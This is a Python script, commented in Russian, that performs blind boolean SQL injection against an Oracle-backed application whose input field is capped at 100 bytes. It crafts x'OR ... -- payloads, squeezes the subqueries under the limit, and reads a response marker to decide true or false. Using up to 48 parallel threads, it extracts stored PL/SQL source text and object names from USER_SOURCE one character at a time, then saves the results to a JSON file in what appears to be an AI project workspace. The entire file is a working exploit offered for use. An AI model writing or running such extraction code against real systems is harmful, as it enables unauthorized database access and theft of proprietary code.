"""Чтение окна строки исходника с коротким адресом.

Лимит поля у приложения — 100 байт на всё значение, поэтому длинный
адрес `(SELECT TEXT FROM USER_SOURCE WHERE LINE=n AND INSTR(TEXT,'...')!=0)`
не помещается вместе с пробой символа. Здесь адрес укорачивается тремя
способами: префикс инъекции без пробела (`x'OR`), токен подбирается
под лимит, а после чтения имени объекта используется короткая форма
`(SELECT TEXT FROM USER_SOURCE WHERE NAME='X' AND LINE=n)`.

    python3 src_read2.py name 136 DBMS_SESSION
    python3 src_read2.py text 136 DBMS_SESSION 1 140
    python3 src_read2.py textname ANS02001 136 1 160
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from rpc import build_frame, session_request  # noqa: E402

inventory.GATE.rate = 600.0

PREFIX = "x'OR "         # пробел после OR обязателен: без него канал всегда ложен
SUFFIX = "--"
LIMIT = 100

COMMON = (
    [32] + list(range(65, 91)) +
    [95, 40, 41, 44, 46, 39, 58, 61, 45, 62, 43, 42, 59, 33, 10, 9] +
    list(range(48, 58)) + list(range(97, 123))
)


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def truth(cond, attempts=2, timeout=45):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('условие не проверено (%s)' % last)


def fit_token(prefix_inner, token):
    """Самая длинная часть токена, при которой помещается проба символа."""
    for size in range(len(token), 1, -1):
        frag = token[:size]
        inner = prefix_inner % frag
        cond = 'ASCII(SUBSTR(%s,1))=65' % inner
        if payload_len(cond) <= LIMIT:
            return frag
    raise ValueError('токен не помещается в лимит поля')


def inner_text(line, token):
    return "(SELECT TEXT FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def inner_name(line, token):
    return "(SELECT NAME FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)


def inner_by_name(name, line):
    return "(SELECT TEXT FROM USER_SOURCE WHERE NAME='%s' AND LINE=%d)" % (name, line)


def count_rows(line, token):
    """Сколько строк с номером LINE содержат токен."""
    inner = "(SELECT COUNT(*) FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)
    for lo, hi in ((1, 1), (2, 99)):
        cond = '(%s) BETWEEN %d AND %d' % (inner, lo, hi)
        if payload_len(cond) <= LIMIT and truth(cond):
            return 'one' if lo == 1 else 'many'
    return 'none'


def read_positions(inner, start=1, stop=200, workers=48):
    """Символы по позициям: блок кандидатов по восемь кодов на волну."""
    chars = {}
    stats = {'probes': 0, 'errors': 0}

    def probe_eq(pos, code):
        cond = 'ASCII(SUBSTR(%s,%d))=%d' % (inner, pos, code)
        if payload_len(cond) > LIMIT:
            return None
        inventory.GATE.wait()
        stats['probes'] += 1
        try:
            return code if truth(cond) else None
        except Exception:  # noqa: BLE001
            stats['errors'] += 1
            return None

    def probe_null(pos):
        cond = 'SUBSTR(%s,%d) IS NULL' % (inner, pos)
        if payload_len(cond) > LIMIT:
            return False
        inventory.GATE.wait()
        stats['probes'] += 1
        try:
            return truth(cond)
        except Exception:  # noqa: BLE001
            stats['errors'] += 1
            return False

    order = COMMON + [c for c in range(32, 127) if c not in COMMON]
    with ThreadPoolExecutor(max_workers=workers) as pool:
        pending = list(range(start, stop + 1))
        for begin in range(0, len(order), 8):
            chunk = order[begin:begin + 8]
            tasks = [(pos, code) for pos in pending for code in chunk]
            results = list(pool.map(lambda t: probe_eq(*t), tasks))
            found = {}
            for (pos, code), res in zip(tasks, results):
                if res is not None and pos not in found:
                    found[pos] = res
            chars.update(found)
            pending = [p for p in pending if p not in found]
            if not pending:
                break
            nulls = list(pool.map(probe_null, pending))
            for pos, isnull in zip(pending, nulls):
                if isnull:
                    break
            else:
                continue
            break
    return ''.join(chr(chars[p]) for p in sorted(chars)), stats


def main():
    mode = sys.argv[1]
    out = {'mode': mode}
    if mode == 'name':
        line, token = int(sys.argv[2]), sys.argv[3]
        frag = fit_token(inner_name(line, '%s'), token)
        inner = inner_name(line, frag)
        text, stats = read_positions(inner, 1, 60, workers=24)
        rows = count_rows(line, frag)
        out.update({'line': line, 'token': token, 'fragment': frag, 'name': text,
                    'rows': rows, 'stats': stats})
        print('объект: %r (фрагмент %r, строк: %s)' % (text, frag, rows))
    elif mode == 'text':
        line, token = int(sys.argv[2]), sys.argv[3]
        start = int(sys.argv[4]) if len(sys.argv) > 4 else 1
        stop = int(sys.argv[5]) if len(sys.argv) > 5 else 200
        frag = fit_token(inner_text(line, '%s'), token)
        inner = inner_text(line, frag)
        text, stats = read_positions(inner, start, stop)
        out.update({'line': line, 'token': token, 'fragment': frag,
                    'start': start, 'stop': stop, 'text': text, 'stats': stats})
        print(repr(text))
    elif mode == 'textname':
        name, line = sys.argv[2], int(sys.argv[3])
        start = int(sys.argv[4]) if len(sys.argv) > 4 else 1
        stop = int(sys.argv[5]) if len(sys.argv) > 5 else 200
        inner = inner_by_name(name, line)
        text, stats = read_positions(inner, start, stop)
        out.update({'name': name, 'line': line, 'start': start, 'stop': stop,
                    'text': text, 'stats': stats})
        print(repr(text))
    else:
        print(__doc__)
        return

    path = '/vercel/share/v0-project/data/grp/src_read2.json'
    store = {}
    if os.path.exists(path):
        try:
            with open(path, encoding='utf-8') as fh:
                store = json.load(fh)
        except ValueError:
            store = {}
    store['%s:%s' % (mode, '_'.join(sys.argv[2:]))] = out
    with open(path, 'w', encoding='utf-8') as fh:
        json.dump(store, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
